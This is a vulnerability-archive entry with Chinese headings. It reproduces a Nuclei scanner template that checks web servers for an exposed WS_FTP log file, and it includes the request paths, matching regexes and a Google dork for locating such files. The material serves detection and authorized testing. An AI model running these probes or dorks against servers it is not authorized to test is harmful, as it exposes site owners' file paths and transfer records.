---
title: 'ws-ftp-log: WS FTP File Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ipswitch
product: ws-ftp-log
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/ws-ftp-log.yaml
biupoc_url: https://poc.biu.life/ti/7dEj74OP2M-JGXaFmAFbgxO09v14s1VHdzTl0dPqbCjWUdT0JlhFfor1b6OtWpcMo3lYYI_myPT_zQ
references:
- https://seclists.org/fulldisclosure/2004/Aug/703
- https://www.invicti.com/web-application-vulnerabilities/possible-ws-ftp-log-file-detected
- https://infosecwriteups.com/when-i-found-error-logs-through-debug-information-cgi-scripts-and-ws-ftp-log-796470a71bea
- https://www.feistyduck.com/library/apache-security/online/apachesc-CHP-11.html
- https://dl.acm.org/doi/pdf/10.1145/1456625.1456634
- https://www.idc-online.com/technical_references/pdfs/information_technology/Securing_Apache_Part_7_Fool_proofing_the_Server_OS.pdf
- https://true-positives.com/hubfs/sample-subscriber-vuln-scan-report-true-positives.pdf
---

# ws-ftp-log: WS FTP File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7dEj74OP2M-JGXaFmAFbgxO09v14s1VHdzTl0dPqbCjWUdT0JlhFfor1b6OtWpcMo3lYYI_myPT_zQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：ws-ftp-log
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WS_FTP software, which is a popular FTP (File Transfer Protocol) client used for transferring files between a local computer and a remote server has its log file exposed.

## PoC

```yaml
id: ws-ftp-log

info:
  name: WS FTP File Disclosure
  author: Hardik-Solanki
  severity: low
  description: WS_FTP software, which is a popular FTP (File Transfer Protocol) client used for transferring files between a local computer and a remote server has its log file exposed.
  classification:
    cpe: cpe:2.3:a:ipswitch:ws_ftp:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: ipswitch
    product: ws_ftp
    google-query: intitle:"Index of" ws_ftp.log
  tags: exposure,ftp,logs,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/ws_ftp.log'
      - '{{BaseURL}}/WS_FTP.LOG'

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - '\d{4}\.\d{2}\.\d{2} \d{2}:\d{2} [A-Z] C:\\'
          - '\d{4}\.\d{2}\.\d{2} \d{2}:\d{2} [A-Z] D:\\'
        condition: or

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100d98b985e3e4ecf3b7187538b2432ff1142d3ca7d37c9bf83bbe377b6d7c3b8830221009a7add85a78c37d3abda46ba563f91061cbcbfbdcd28c00d166c8ec447972d92:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ws-ftp-log-ws-ftp-file-disclosure.yaml`](../../pocs/2025/2025_ws-ftp-log-ws-ftp-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/ws-ftp-log.yaml
- https://seclists.org/fulldisclosure/2004/Aug/703
- https://www.invicti.com/web-application-vulnerabilities/possible-ws-ftp-log-file-detected
- https://infosecwriteups.com/when-i-found-error-logs-through-debug-information-cgi-scripts-and-ws-ftp-log-796470a71bea
- https://www.feistyduck.com/library/apache-security/online/apachesc-CHP-11.html
- https://dl.acm.org/doi/pdf/10.1145/1456625.1456634
- https://www.idc-online.com/technical_references/pdfs/information_technology/Securing_Apache_Part_7_Fool_proofing_the_Server_OS.pdf
- https://true-positives.com/hubfs/sample-subscriber-vuln-scan-report-true-positives.pdf
